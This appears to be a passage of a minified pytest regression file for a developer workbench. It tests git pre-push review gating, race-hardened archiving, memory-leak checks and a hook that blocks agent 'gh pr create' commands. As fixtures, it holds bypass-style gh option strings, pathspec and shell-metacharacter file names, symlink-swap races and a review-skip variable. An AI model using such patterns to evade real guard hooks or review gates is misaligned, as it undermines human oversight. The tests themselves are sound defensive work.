 assert t==v;c=tp/'u10-home';a=dict(_env(c),CODEX_HOME=str(c/_S60));assert _rc0([str(REPO/_S5)],a);s=c/_S22/_S7;r=tp/'u10-bare.git';b=c/'code'/'u10-repo';b.parent.mkdir(parents=True,exist_ok=True);_init_bare(r,a);_run_ok([i,'init','-q','-b','main',str(b)],a);_setup_repo_cfg(b,r,a);(b/'x.rs').write_text(_F1);_gac(b,a,'init','.');assert _rc0([str(s),_S38,_S30,str(b),_S16],a);n=b/'.git'/_T8;n.write_text('lock');assert _run_c([str(REPO/_S5),_S20],a).returncode!=0;assert s.is_file();n.unlink();o=c/'.gitconfig.lock';o.write_text('lock');assert _run_c([str(REPO/_S5),_S20],a).returncode!=0;assert(c/_S42/_B5/_P6).is_file();o.unlink();assert _rc0([str(REPO/_S5),_S20],a);assert not s.exists();assert _rc0([i,'-C',str(b),'push','-q','-u',_S34,'main'],a);g=tp/'sym-gitconfig-home';g.mkdir();l=tp/'dotfiles-gitconfig';l.write_text('[user]\n\tname = Dotfiles\n');(g/_S45).symlink_to(l);L=_run_t([str(REPO/_S5)],dict(_env(g),CODEX_HOME=str(g/_S60)));assert L.returncode!=0;assert l.read_text()=='[user]\n\tname = Dotfiles\n';assert not(g/_S22/_S66).exists();G=tp/'origin-r10.git';d=tp/'code'/'proj-r10';d.parent.mkdir(parents=True,exist_ok=True);_init_bare(G,m);_run_ok([i,'init','-q','-b','main',str(d)],m);_setup_repo_cfg(d,G,m);(d/_S67).write_text(_S85);_gac(d,m,'init','.');_push_seed(d,m,'main');(d/_S67).write_text(_J5);(d/'mod.wasm').write_bytes(b'\x00asm\x01\x00\x00\x00\x00\xff');(d/'nav.mesh').write_bytes(b'MESH\x00\x01\x02\x03');(d/'lut.bin').write_bytes(b'\x00\x01\x02\x03\x00\xff');_gac(d,m,'rust + binary assets','.');_stub_cdx_ok(tp);assert _rc0([cr,_S9,_A0,_S32,'code',_S33,_A5,_S30,str(d),_S35,_S1],m);assert _rc0([i,'-C',str(d),'push',_S34,'main'],m)
 for I in('gh pr view "$PR_NUMBER"','gh issue list --assignee "$USER"','gh api "repos/$OWNER/$REPO/pulls"'):C=_run_t([H],m,input=json.dumps({_S13:'ro10','cwd':str(d),_S19:'Bash',_S15:{_S36:I}}));assert C.returncode==0 and C.stdout==''
 p=tp/'anc-race-lab';p.mkdir();(p/_H4).write_text('clean\n');outside_target=tp/'outside-escaped-dir';outside_target.mkdir();y=tp/_S39/'nested_anc'/'arch'
 def _swap_dest_ancestor():
  a=tp/_S39/'nested_anc'
  if a.exists():_sh.rmtree(a)
  a.parent.mkdir(parents=True,exist_ok=True);a.symlink_to(outside_target)
 w=os.environ.get(_S11);os.environ[_S11]=str(tp/_A1)
 try:F=x.main([str(p),str(y)],_after_scan_hook=_swap_dest_ancestor)
 finally:
  if w is None:os.environ.pop(_S11,None)
  else:os.environ[_S11]=w
 assert F==2 and(not(outside_target/'arch').exists());J=u.prepare_bevy_env(_S59,{'RUST_LOG':'warn,bevy_render=warn'});assert 'bevy_render::renderer=info' in J['RUST_LOG'];k=tp/'orca-cooldown-stub';h=tp/'orca-retried';_stub(k, f"#!/bin/sh\necho 1 > {str(h)!r}\necho '[]'\n");B=f.time.time();M=f._exe_fingerprint(str(k));z={'orca_wt_list':{'fp':M,'ow_sig':'','ts':B-70.0,'deferred_ts':B-65.0,'items':[]}};N=f._Deadline(f.time.perf_counter(),500.0,deep=False);K,A=f._orca_worktree_items(str(k),z,[False],N);assert A is True and h.is_file()
def test_round11_codex_convergence(tmp_path):
 tp=tmp_path;import shutil as _sh;import sys as _sys
 if str(REPO/'lib')not in _sys.path:_sys.path.insert(0,str(REPO/'lib'))
 import wbconf as _wbc;import wbverify as _wbv;o=_ec(tp);d=REAL_GIT;_inst_ok(o);F=_load_script('cr_r11',REPO/'bin'/_S6);w=_load_script('arch_r11',REPO/'bin'/_S14);C=_load_script('wbs_r11',REPO/'bin'/_S27);r=_load_script('wbrun_r11',REPO/'bin'/_S66);H=str(tp/_S4/_S43);D=_lbin(tp,_S76);s=_lbin(tp,_S66);g=tp/'code'/'proj-r11';g.parent.mkdir(parents=True,exist_ok=True);_run_ok([d,'init','-q','-b','main',str(g)],o);_g(d,g,o,_S31,_S50,_B3);_g(d,g,o,_S31,_S52,'T');(g/_S67).write_text('pub fn a() -> i32 { 1 }\n');_gac(g,o,'base','.');(g/_S67).write_text('pub fn a() -> i32 { 999 }\n');(g/':!lib.rs').write_text('magic trick\n');_run_ok([d,'--literal-pathspecs','-C',str(g),'add',_S67,':!lib.rs'],o);_g(d,g,o,_S49,'-q','-m','pathspec trick');_lbl,n=F.read_diff(str(g),_M0);assert '+pub fn a() -> i32 { 999 }' in n and ':!lib.rs' in n;l=tp/'src-lab-11';l.mkdir();(l/_E7).write_text('v2\n');dest_arch=tp/_S39/'arch11';dest_arch.mkdir(parents=True);(dest_arch/_D7).write_text('v1\n')
 def _replace_dest_leaf():
  a=tp/_S39/'arch11-moved';dest_arch.rename(a);dest_arch.mkdir();(dest_arch/'unrelated_precious.txt').write_text(_M8)
 u=os.environ.get(_S11);os.environ[_S11]=str(tp/_A1)
 try:I=w.main([str(l),str(dest_arch),_S75],_before_publish_hook=_replace_dest_leaf)
 finally:
  if u is None:os.environ.pop(_S11,None)
  else:os.environ[_S11]=u
 assert I==2 and(dest_arch/'unrelated_precious.txt').is_file();c=tp/'u11-home';e=dict(_env(c),CODEX_HOME=str(c/_S60));assert _rc0([str(REPO/_S5)],e);k=c/_S22/_S7;b=c/'code'/'r11-tracked';b.parent.mkdir(parents=True,exist_ok=True);_run_ok([d,'init','-q','-b','main',str(b)],e);E=os.environ.get('HOME');v=os.environ.get(_S0);os.environ['HOME']=str(c);os.environ[_S0]=str(c/_S10)
 try:
  A=_wbc.atomic_write_json;_wbc.atomic_write_json=lambda*a,**kw:(_ for _ in()).throw(OSError('ENOSPC meta'))
  try:
   h=False
   try:_wbv.preserve_local_hooks_for_repo(b,str(k))
   except(OSError,RuntimeError):h=True
   assert h
  finally:_wbc.atomic_write_json=A
  assert _run_c([d,'-C',str(b),_S31,_S37,_A3,_S2],e).returncode==1;assert not(b/_S44/_S3).exists();B=_wbv.record_repo_hook_install;_wbv.record_repo_hook_install=lambda*a,**kw:(_ for _ in()).throw(OSError('ENOSPC reg'))
  try:
   j=False
   try:_wbv.preserve_local_hooks_for_repo(b,str(k))
   except(OSError,RuntimeError):j=True
   assert j
  finally:_wbv.record_repo_hook_install=B
  assert _run_c([d,'-C',str(b),_S31,_S37,_A3,_S2],e).returncode==1;assert not(b/_S44/_S3).exists()
 finally:
  if E is not None:os.environ['HOME']=E
  if v is None:os.environ.pop(_S0,None)
  else:os.environ[_S0]=v
 assert _rc0([str(k),_S38,_S30,str(b),_S16],e);m=tp/'r11-unmounted';b.rename(m);assert _run_c([str(REPO/_S5),_S20],e).returncode!=0;assert k.is_file();m.rename(b);t=(c/_S45).read_text();(c/_S45).write_text('[core\nbroken_syntax\n');assert _run_c([str(REPO/_S5),_S20],e).returncode!=0;assert(c/_S42/_B5/_P6).is_file();(c/_S45).write_text(t);assert _rc0([str(REPO/_S5),_S20],e)
 for G in('gh pr --repo owner/repo create --title "t"','gh pr -R owner/repo create --title "t"'):K=_run_t([H],o,input=json.dumps({_S13:'s11','cwd':str(g),_S19:'Bash',_S15:{_S36:G}}));assert 'deny' in K.stdout
 f=tp/_A1/'MemoryLeak';p=tp/'sym-to-vault-mem';p.symlink_to(f)
 for x in(f,p):J=_run_t([D,'add','Leak test','--global',_J3,'x'],dict(o,FACTORIO_WB_MEMORY_DIR=str(x)));assert J.returncode!=0 and(not f.exists())
 i=tp/'world-writable-logs';i.mkdir();os.chmod(i,511);y=_run_t([s,_S59,'--','true'],dict(o,WB_LOG_DIR=str(i)));assert y.returncode!=0;z=r.prepare_bevy_env(_S59,{'RUST_LOG':'bevy_render::renderer=info,bevy_render::renderer=off'});assert z['RUST_LOG'].endswith('bevy_render::renderer=info');assert C._resolve_merge_base('/nonexistent-git-dir','a'*40,'b'*40,0.05)=='';q=(REPO/_Q4/_S6/_S53).read_text();assert _K6 in q and _K5 in q and('01_REFERENCE_*' not in q)
def test_r12_reg(tmp_path:Path):
 tp=tmp_path;import datetime as _dt;import sys as _sys
 if str(REPO/"lib")not in _sys.path:_sys.path.insert(0,str(REPO/"lib"))
 import wbconf as _wbc;import wbverify as _wbv;r=_ec(tp);b=REAL_GIT;_inst_ok(r);P=_lbin(tp,_S6);Z=_lbin(tp,_S7);B=_lbin(tp,_S27);U=str(tp/_S4/_S43);c=_load_script("arch_r12",REPO/"bin"/_S14);Q=_load_script("mi_r12",REPO/_F2/_S71);T=tp/"b12.git";f=tp/"code"/"p12";f.parent.mkdir(parents=True,exist_ok=True);_init_bare(T,r);_run_ok([b,"init","-q","-b","main",str(f)],r);_setup_repo_cfg(f,T,r);(f/_S67).write_text("pub fn f() -> i32 { 1 }\n");_gac(f,r,"init",".");_push_seed(f,r,"main");(f/_S67).write_text("pub fn f() -> i32 { 42 }\n");_gac(f,r,"feat",".");k=tp/"seen-prompt.txt";_stub(tp/_S22/_A0,f"#!/bin/sh\ncat > {str(k)!r}\nprintf 'Verdict: OK\\n### Blocker\\nNone\\n'\n");M=dict(r,GIT_LITERAL_PATHSPECS="1");assert _rc0([P,_S9,_A0,_S32,"code",_S33,"g",_S30,str(f),_S35,_S1],M);assert "+pub fn f() -> i32 { 42 }" in k.read_text();L=_run_t([U],r,input=json.dumps({_S13:"s12","cwd":str(f),_S19:"Bash",_S15:{_S36:'gh pr create -dHother-branch --title "t" --body "b"'}}));assert "deny" in L.stdout
 for fail_target in("lstat","fsync"):
  W=tp/f"s12-{fail_target}";W.mkdir();(W/_J7).write_text("NEW\n");X=tp/_S39/f"d12-{fail_target}";X.mkdir(parents=True);h=f"OLD_ARCHIVE_{fail_target}\n";(X/"precious_old.txt").write_text(h);E=tp/f"state12-{fail_target}";orig_exch=c._linux_rename_exchange;orig_lstat=c.os.lstat;orig_fsync=c.os.fsync;exchanged_stage=[None]
  def _wrap_exch(pa,*a,**kw):
   ok,b=orig_exch(pa,*a,**kw)
   if ok:exchanged_stage[0]=Path(pa)
   return ok,b
  def _boom_lstat(p):
   if exchanged_stage[0]is not None and fail_target=="lstat" and _E1 in str(p):raise OSError("injected post-exchange lstat failure")
   return orig_lstat(p)
  def _boom_fsync(fd):
   if exchanged_stage[0]is not None and fail_target=="fsync":raise OSError("injected post-exchange fsync failure")
   return orig_fsync(fd)
  K,F,y=os.environ.get(_S11),os.environ.get("HOME"),os.environ.get(_S0);os.environ[_S11]=str(tp/_A1);os.environ["HOME"]=str(tp);os.environ[_S0]=str(E);c._linux_rename_exchange=_wrap_exch;c.os.lstat=_boom_lstat;c.os.fsync=_boom_fsync
  try:Y=c.main([str(W),str(X),_S75])
  finally:
   c._linux_rename_exchange=orig_exch;c.os.lstat=orig_lstat;c.os.fsync=orig_fsync
   if K is None:os.environ.pop(_S11,None)
   else:os.environ[_S11]=K
   if F is not None:os.environ["HOME"]=F
   if y is None:os.environ.pop(_S0,None)
   else:os.environ[_S0]=y
  assert Y!=0 and exchanged_stage[0]is not None;assert(exchanged_stage[0]/"precious_old.txt").read_text()==h
 G=tp/"h12";o=dict(_env(G),CODEX_HOME=str(G/_S60));assert _rc0([str(REPO/_S5)],o);N=G/_S22/_S7;i=G/"code"/"r12";i.parent.mkdir(parents=True,exist_ok=True);_run_ok([b,"init","-q","-b","main",str(i)],o);_g(b,i,o,_S31,_S50,_B3);_g(b,i,o,_S31,_S52,"T");(i/_E7).write_text("1\n");_gac(i,o,"init",".");l=i/".custom-hooks";l.mkdir();_g(b,i,o,_S31,_S37,_S2,str(l));z=G/_S10/_B5/_R2;z.parent.mkdir(parents=True,exist_ok=True);z.write_text("{corrupt_json");assert _run_c([str(N),_S38,_S30,str(i)],o).returncode!=0;assert z.read_text()=="{corrupt_json";assert not(l/_S3).exists();z.unlink();C=tp/"wt12-linked";_g(b,i,o,_S58,"add","-q","-b","feat12",str(C));assert _rc0([str(N),_S38,_S30,str(C),_S16],o);v=str((i/_S44).resolve());O,J=os.environ.get("HOME"),os.environ.get(_S0);os.environ["HOME"]=str(G);os.environ[_S0]=str(G/_S10);D=_wbv.record_repo_hook_install;_wbv.record_repo_hook_install=lambda*a,**kw:(_ for _ in()).throw(RuntimeError("reg fail on reinstall"))
 try:
  u=False
  try:_wbv.preserve_local_hooks_for_repo(C,str(N))
  except RuntimeError:u=True
  assert u
 finally:
  _wbv.record_repo_hook_install=D
  if O is not None:os.environ["HOME"]=O
  if J is None:os.environ.pop(_S0,None)
  else:os.environ[_S0]=J
 w=_run_t([b,"-C",str(i),_S31,_S37,_A3,_S2],o).stdout.strip();assert os.path.realpath(w)==v;_g(b,i,o,_S58,"remove","--force",str(C));assert not C.exists();assert _rc0([str(REPO/_S5),_S20],o);A=_run_t([b,"-C",str(i),_S31,_S37,_A3,_S2],o).stdout.strip();assert A==str(l)and not(i/_S44/_S3).exists();s=tp/"priv-mem";s.mkdir();(s/"feedback_test.md").write_text("---\nname: 'T'\ndescription: 'D'\ntype: feedback\nscope: global\n---\nAlways test lavapipe shader.\n");t=tp/_A1/"StateLeak";m=tp/"sym-state-leak";m.symlink_to(t);V={_R8:str(tp/_A1),"memory_dir":str(s),"name":"T"}
 for R in(t,m):S=Q.decide({"event":_A9,_S13:"s12","cwd":str(f),_A9:"lavapipe shader test"},V,str(R),_dt.datetime.now());assert S is None and not t.exists()
 d=tp/'sp $dollar "dbl\'sng home';d.mkdir();j=dict(_env(d),CODEX_HOME=str(d/_S60));assert _rc0([str(REPO/_S5)],j);I=tp/"wbare.git";e=d/"code"/"wrepo";e.parent.mkdir(parents=True,exist_ok=True);_init_bare(I,j);_run_ok([b,"init","-q","-b","main",str(e)],j);_setup_repo_cfg(e,I,j);(e/"f.rs").write_text(_F1);_gac(e,j,"init",".");n=_run_t([b,"-C",str(e),"push","-u",_S34,"main"],j);assert n.returncode!=0 and "[wb-pre-push]" in n.stderr;assert _rc0([b,"-C",str(e),"push","-u",_S34,"main"],dict(j,REVIEW_SKIP="ok"));(f/"untracked_new.rs").write_text("pub fn u() {}\n");g=tp/"tmp12";g.mkdir();q=g/"my space $lab";q.mkdir();(q/"big.png").write_bytes(b"\x89PNG\r\n\x1a\n"+(b"\x00"*(11*1024*1024)));H=_run_t([B],r);assert any("p12" in ln and "dirty" in ln for ln in H.stdout.splitlines());x=_run_t([B,_G4],dict(r,WB_TMP_DIR=str(g)));assert "'my space $lab'" in x.stdout or "my space $lab'" in x.stdout
def test_r13_reg(tmp_path:Path):
 tp=tmp_path;import datetime as _dt;import sys as _sys
 if str(REPO/"lib")not in _sys.path:_sys.path.insert(0,str(REPO/"lib"))
 g=_ec(tp);c=REAL_GIT;_inst_ok(g);t=_lbin(tp,_S6);u=_lbin(tp,_S7);n=_lbin(tp,_S27);z=str(tp/_S4/_S43);e=_load_script("arch_r13",REPO/"bin"/_S14);v=_load_script("mi_r13",REPO/_F2/_S71);y=tp/"b13.git";b=tp/"code"/"p13";b.parent.mkdir(parents=True,exist_ok=True);_init_bare(y,g);_run_ok([c,"init","-q","-b","main",str(b)],g);_setup_repo_cfg(b,y,g);(b/"old_name.rs").write_text("pub fn keep_me() -> i32 { 7 }\n");_gac(b,g,"init",".");_push_seed(b,g,"main");_g(c,b,g,"mv","old_name.rs","new_name.rs");(b/"cr\rmod.rs").write_text("pub fn cr_delta() -> i32 { 1337 }\n");_run_ok([c,"--literal-pathspecs","-C",str(b),"add","cr\rmod.rs"],g);_g(c,b,g,_S49,"-q","-m","mv + cr filename");j=tp/"seen13.txt";_stub(tp/_S22/_A0,f"#!/bin/sh\ncat > {str(j)!r}\nprintf 'Verdict: OK\\n### Blocker\\nNone\\n'\n");assert _rc0([t,_S9,_A0,_S32,"code",_S33,"g",_S30,str(b),_S35,_S1],g);assert "+pub fn cr_delta() -> i32 { 1337 }" in j.read_text();o=_run_t([z],g,input=json.dumps({_S13:"s13","cwd":str(b),_S19:"Bash",_S15:{_S36:"gh pr create --label --title --head other-branch"}}));assert "deny" in o.stdout;h=b/_S44/"_";h.mkdir(parents=True,exist_ok=True);i=tp/"hook-bname.txt";_stub(h/"helper.sh",f"#!/bin/sh\nrecord_bname() {{ printf '%s' \"$1\" > {str(i)!r}; }}\n");_stub(b/_S44/_S3,"#!/bin/sh\n. \"$(dirname -- \"$0\")/_/helper.sh\"\nrecord_bname \"$(basename \"$0\")\"\n[ \"$(basename \"$0\")\" = \"pre-push\" ]\n",);assert _rc0([u,_S38,_S30,str(b),_S16],g);assert _rc0([c,"-C",str(b),"push",_S34,"main"],g);assert i.read_text()==_S3;p=tp/"s13-ki";p.mkdir();(p/"n.txt").write_text("N\n");q=tp/_S39/"d13-ki";q.mkdir(parents=True);(q/"ki_old.txt").write_text("KI_PRECIOUS\n");orig_ex13=e._linux_rename_exchange;ki_stage=[None]
 def _ex_then_sigint(pa,*a,**kw):
  ok,b=orig_ex13(pa,*a,**kw)
  if ok:ki_stage[0]=Path(pa);raise KeyboardInterrupt("simulated SIGINT right after renameat2")
  return ok,b
 l,s,m=os.environ.get(_S11),os.environ.get("HOME"),os.environ.get(_S0);os.environ[_S11]=str(tp/_A1);os.environ["HOME"]=str(tp);os.environ[_S0]=str(tp/"state13-ki");e._linux_rename_exchange=_ex_then_sigint;k=False
 try:e.main([str(p),str(q),_S75])
 except KeyboardInterrupt:k=True
 finally:
  e._linux_rename_exchange=orig_ex13
  if l is None:os.environ.pop(_S11,None)
  else:os.environ[_S11]=l
  if s is not None:os.environ["HOME"]=s
  if m is None:os.environ.pop(_S0,None)
  else:os.environ[_S0]=m
 assert k and ki_stage[0]is not None and(ki_stage[0]/"ki_old.txt").read_text()=="KI_PRECIOUS\n";f=tp/"perm-mem";f.mkdir();os.chmod(f,0o755);(f/"feedback_p.md").write_text("---\nname: 'Vulkan ICD Rule'\ndescription: 'Check Vulkan ICD'\ntype: feedback\nscope: global\ntriggers: 'vulkan'\n---\nAlways check vulkan icd.\n");d=tp/"perm-state";d.mkdir();os.chmod(d,0o755);w=os.umask(0)
 try:x=v.decide({"event":_A9,_S13:"sp13","cwd":str(b),_A9:"check vulkan icd"},{_R8:str(tp/_A1),"memory_dir":str(f),"name":"T"},str(d),_dt.datetime.now())
 finally:os.umask(w)
 assert x is not None;assert(d.lstat().st_mode&0o077)==0;assert((d/"fts-cache.sqlite").lstat().st_mode&0o077)==0;r=_run_t([n],g);assert "no active cached cooldowns" in r.stdout and "all pools ready" not in r.stdout
def test_r14_reg(tmp_path:Path):
 tp=tmp_path;import re as _re;import sys as _sys
 if str(REPO/"lib")not in _sys.path:_sys.path.insert(0,str(REPO/"lib"))
 h=_ec(tp);b=REAL_GIT;_inst_ok(h);z=_lbin(tp,_S6);A=_lbin(tp,_S7);n=_lbin(tp,_S76);B=_load_script("cr_r14",REPO/"bin"/_S6);t=_load_script("wbs_r14",REPO/"bin"/_S27);e=_load_script("arch_r14",REPO/"bin"/_S14);C=tp/"b14.git";a=tp/"code"/"game";a.parent.mkdir(parents=True,exist_ok=True);_init_bare(C,h);_run_ok([b,"init","-q","-b","main",str(a)],h);_setup_repo_cfg(a,C,h);(a/_S91).write_text(".gitattributes -diff\n");_gac(a,h,"init",".");_push_seed(a,h,"main");(a/_S91).write_text(".gitattributes -diff\n*.lua -diff\n");_gac(a,h,"attr update",".");F,x=B.read_diff(str(a),_S1);assert "+*.lua -diff" in x;f=a/".husky"/"_";f.mkdir(parents=True);_stub(a/".husky"/_S3,"#!/bin/sh\necho 'HUSKY_PARENT_REJECT' >&2\nexit 1\n");_stub(f/_S3,'#!/bin/sh\nexec "$(dirname -- "$0")/../pre-push" "$@"\n');_g(b,a,h,_S31,_S37,_S2,str(f));assert _rc0([A,_S38,_S30,str(a)],h);(a/_S95).write_text(".husky/\n");_gac(a,h,"ignore local husky dir",_S95);_stub_cdx_ok(tp);assert _rc0([z,_S9,_A0,_S32,"code",_S33,"g",_S30,str(a),_S35,_S1],h);o=_run_t([b,"-C",str(a),"push",_S34,"main"],h);assert o.returncode!=0 and "HUSKY_PARENT_REJECT" in o.stderr;c=tp/"code-game";c.mkdir();m=_re.sub(_S77,"-",str(a.resolve()));assert m==_re.sub(_S77,"-",str(c.resolve()));u=tp/_D5/m/_S99;u.mkdir(parents=True);(u/"private_outside.md").write_text("---\nname: Outside\ntype: user\n---\nOUTSIDE_CODE_GAME_SECRET\n");v=_run_t([n,_C4,_E9],h);assert v.returncode==0 and "ambiguous" in v.stderr.lower();g=tp/_S26;w="\n".join(p.read_text()for p in g.glob("*.md"))if g.is_dir()else "";assert "OUTSIDE_CODE_GAME_SECRET" not in w;q=_run_t([n,_C4,_E9,"--map",f"{m}={a}"],h);assert q.returncode==0;j="\n".join(p.read_text()for p in g.glob("*.md"));assert "OUTSIDE_CODE_GAME_SECRET" in j;d=tp/"gh-switch-home";k=d/"hooks-v1";l=d/"hooks-v2";k.mkdir(parents=True);l.mkdir(parents=True);_stub(k/_S3,"#!/bin/sh\necho 'USER_HOOK_V1'\n");_stub(l/_S3,"#!/bin/sh\necho 'USER_HOOK_V2'\n");i=dict(_env(d),CODEX_HOME=str(d/_S60));_run_ok([b,_S31,_S92,str(d/_S45),_S2,str(k)],i);assert _rc0([str(REPO/_S5)],i);_run_ok([b,_S31,_S92,str(d/_S45),_S2,str(l)],i);assert _rc0([str(REPO/_S5)],i);assert _rc0([str(REPO/_S5),_S20],i);assert "USER_HOOK_V1" in(k/_S3).read_text()and not(k/_S8).exists();assert "USER_HOOK_V2" in(l/_S3).read_text()and not(l/_S8).exists();fsynced_dirs=[];orig_fdir=e.wbconf.fsync_dir
 def _rec_fdir(dp,strict=False):fsynced_dirs.append((str(dp),bool(strict)));return orig_fdir(dp,strict=strict)
 E=tp/"s14-nested";(E/"sub"/"deep").mkdir(parents=True);(E/"sub"/"deep"/"f.txt").write_text("hi\n");G=tp/_S39/"d14-nested";r,y,s=os.environ.get(_S11),os.environ.get("HOME"),os.environ.get(_S0);os.environ[_S11],os.environ["HOME"],os.environ[_S0]=str(tp/_A1),str(tp),str(tp/"st14");e.wbconf.fsync_dir=_rec_fdir
 try:assert e.main([str(E),str(G)])==0
 finally:
  e.wbconf.fsync_dir=orig_fdir
  if r is None:os.environ.pop(_S11,None)
  else:os.environ[_S11]=r
  if y is not None:os.environ["HOME"]=y
  if s is None:os.environ.pop(_S0,None)
  else:os.environ[_S0]=s
 assert any(p.endswith("/sub/deep")and st for p,st in fsynced_dirs);D=a/".git"/"FETCH_HEAD"
 if D.exists():D.unlink()
 assert t._fetch_age_label(str((a/".git").resolve()),1_700_000_000.0)=="fetch age unknown"
def test_r15_reg(tmp_path:Path):
 tp=tmp_path;import hashlib as _hl;import re as _re;import sys as _sys
 if str(REPO/"lib")not in _sys.path:_sys.path.insert(0,str(REPO/"lib"))
 import wbverify as _wbv;e=_ec(tp);b=REAL_GIT;_inst_ok(e);w=_lbin(tp,_S6);x=_lbin(tp,_S7);E=_lbin(tp,_S76);F=str(tp/_S4/_S43);K=_load_script("cr_r15",REPO/"bin"/_S6);B=_load_script("arch_r15",REPO/"bin"/_S14);k=_load_script("wbrun_r15",REPO/"bin"/_S66);g=_load_script("wbs_r15",REPO/"bin"/_S27);f=tp/"submod-r15";_run_ok([b,"init","-q","-b","main",str(f)],e);_g(b,f,e,_S31,_S50,_B3);_g(b,f,e,_S31,_S52,"T");(f/"sub.txt").write_text("v1\n");_gac(f,e,"sub v1",".");C=_run_ok([b,"-C",str(f),_S41,"HEAD"],e,capture_output=True,text=True).stdout.strip();(f/"sub.txt").write_text("v2\n");_g(b,f,e,_S49,"-am","sub v2","-q");q=_run_ok([b,"-C",str(f),_S41,"HEAD"],e,capture_output=True,text=True).stdout.strip();y=tp/"b15.git";c=tp/"code"/"p15";c.parent.mkdir(parents=True,exist_ok=True);_init_bare(y,e);_run_ok([b,"init","-q","-b","main",str(c)],e);_g(b,c,e,_S31,_S50,_B3);_g(b,c,e,_S31,_S52,"T");_g(b,c,e,_S31,"diff.ignoreSubmodules","all");_g(b,c,e,_B1,"add",_S34,str(y));(c/"vendor"/"sub").mkdir(parents=True);(c/_S67).write_text("pub fn x() -> i32 { 1 }\n");_g(b,c,e,"add",_S67);_g(b,c,e,_R5,"--add","--cacheinfo",f"160000,{C},vendor/sub");_g(b,c,e,_S49,"-q","-m","commit A");_push_seed(c,e,"main");l=b"RELEASE_BINARY_V1\n";(c/"app.bin").write_bytes(l);(c/_S69).write_text(f"{_hl.sha256(l).hexdigest()}  app.bin\n");(c/"SHA256SUMS.asc").write_text("-----BEGIN PGP SIGNATURE-----\niQIzBAABCAAdFiEE...\n-----END PGP SIGNATURE-----\n");(c/"SHA256SUMS.sig").write_bytes(b"\x00\x01DETACHED_SIG_BYTES\xff");(c/_S67).write_text("pub fn x() -> i32 { 2 }\n");_g(b,c,e,"add","app.bin",_S69,"SHA256SUMS.asc","SHA256SUMS.sig",_S67);_g(b,c,e,_R5,"--add","--cacheinfo",f"160000,{q},vendor/sub");_g(b,c,e,_S49,"-q","-m","commit B");P,v=K.read_diff(str(c),_S1);assert q[:12]in v and "+pub fn x() -> i32 { 2 }" in v;_stub_cdx_ok(tp);assert _rc0([w,_S9,_A0,_S32,"code",_S33,"g",_S30,str(c),_S35,_S1],e);assert _rc0([b,"-C",str(c),"push",_S34,"main"],e);D=_run_ok([b,"-C",str(c),_S41,_N5],e,capture_output=True,text=True).stdout.strip();_g(b,c,e,_S21,"-q","-b","feat-rewind");(c/_S67).write_text("pub fn x() -> i32 { 3 }\n");_g(b,c,e,_S49,"-am","commit C","-q");assert _rc0([w,_S9,_A0,_S32,"code",_S33,"g",_S30,str(c),_S35,_S1],e);assert _run_t([F],e,input=json.dumps({_S13:"s15","cwd":str(c),_S19:"Bash",_S15:{_S36:_K9}})).stdout=="";_run_ok([b,_T2,str(y),"update-ref","refs/heads/main",D],e);L=_run_t([F],e,input=json.dumps({_S13:"s15","cwd":str(c),_S19:"Bash",_S15:{_S36:"gh pr create --title rewound"}}));assert "deny" in L.stdout;O=tp/"s15";O.mkdir();(O/_J7).write_text("NEW\n");d15=tp/_S39/"d15";d15.mkdir(parents=True);(d15/"orig.txt").write_text("V1\n");z,I,A=os.environ.get(_S11),os.environ.get("HOME"),os.environ.get(_S0);os.environ[_S11],os.environ["HOME"],os.environ[_S0]=str(tp/_A1),str(tp),str(tp/"st15")
 try:M=B.main([str(O),str(d15),_S75],_before_publish_hook=lambda:(d15/_M7).write_text("DO_NOT_LOSE\n"),)
 finally:
  if z is None:os.environ.pop(_S11,None)
  else:os.environ[_S11]=z
  if I is not None:os.environ["HOME"]=I
  if A is None:os.environ.pop(_S0,None)
  else:os.environ[_S0]=A
 assert M==2;t=list((tp/"st15").rglob(_M7))+list((tp/_A1).rglob(_M7));assert any(p.read_text()=="DO_NOT_LOSE\n" for p in t);d=tp/"dangling-hooks";d.mkdir();(d/_S3).symlink_to("/nonexistent/user/hook-target");_wbv.install_pre_push_hook_at(d,x);assert os.path.islink(d/_S8);(d/_S3).unlink();(d/_S3).symlink_to(_F7);_wbv.install_pre_push_hook_at(d,x);assert os.readlink(d/_S8)=="/nonexistent/user/hook-target";assert os.readlink(d/_C2)==_F7;_wbv.uninstall_pre_push_hook_at(d);assert os.path.islink(d/_S3)and os.readlink(d/_S3)==_F7;G=tp/"rgsub";m=G/"code";j=tp/"rgsub-code";m.mkdir(parents=True);j.mkdir(parents=True);n=_re.sub(_S77,"-",str(m.resolve()));assert n==_re.sub(_S77,"-",str(j.resolve()));u=tp/"claude-rg"/n/_S99;u.mkdir(parents=True);(u/"leak_global.md").write_text("---\nname: G\ntype: user\n---\nCOLLIDING_ROOT_GLOBAL_SECRET\n");r=_run_t([E,_C4,_E9,_H7,_S90,str(tp/"claude-rg"),_Q1,str(m)],e);assert r.returncode==0 and "ambiguous" in r.stderr.lower();o=tp/_S26;H="\n".join(p.read_text()for p in o.glob("*.md"))if o.is_dir()else "";assert "COLLIDING_ROOT_GLOBAL_SECRET" not in H;h=k.extract_selected_adapter_records_from_lines(['{"event":"selected_adapter","name":"AdapterX","device_type":"DiscreteGpu","backend":"Vulkan","driver":"NVIDIA"}','{"event":"selected_adapter","name":"AdapterX","device_type":"DiscreteGpu","backend":"Vulkan","driver":"llvmpipe"}',]);assert len(h)==2;N,_=k.verify_adapter_records(_S51,h);assert not N;i=tp/"exp-vault";(i/"Log").mkdir(parents=True);(i/"Projects").mkdir(parents=True);_run_ok([b,"init","-q","-b","main",str(i)],e);_setup_repo_cfg(i,y,e);_g(b,i,e,_S49,_Q2,"-q","-m","v")
 # Fast vault status can resolve refs without calling the Git fallback.
 exp_dl = g._Deadline(g.time.perf_counter(), 5000.0, deep=False)
 read_refs = g._read_refs_pure_python

 def _expire_after_refs(*args, **kwargs):
  refs = read_refs(*args, **kwargs)
  exp_dl.deadline = 0.0
  return refs

 g._read_refs_pure_python = _expire_after_refs
 try:
  J = g.section_vault(
   {_R8: str(i), "voice_profile": str(i / "vp.md"), "recall_skip_pages": []},
   {"vault-backup.timer": "inactive"},
   exp_dl,
  )
 finally:
  g._read_refs_pure_python = read_refs
 assert exp_dl.deadline == 0.0, "deadline hook did not run"
 s=next((ln for ln in J if "git" in ln),"");assert "[deferred: use --deep]" in s and "no upstream" not in s
def test_r16_reg(tmp_path:Path):
 c=tmp_path;import sys as _sys
 if str(REPO/"lib")not in _sys.path:_sys.path.insert(0,str(REPO/"lib"))
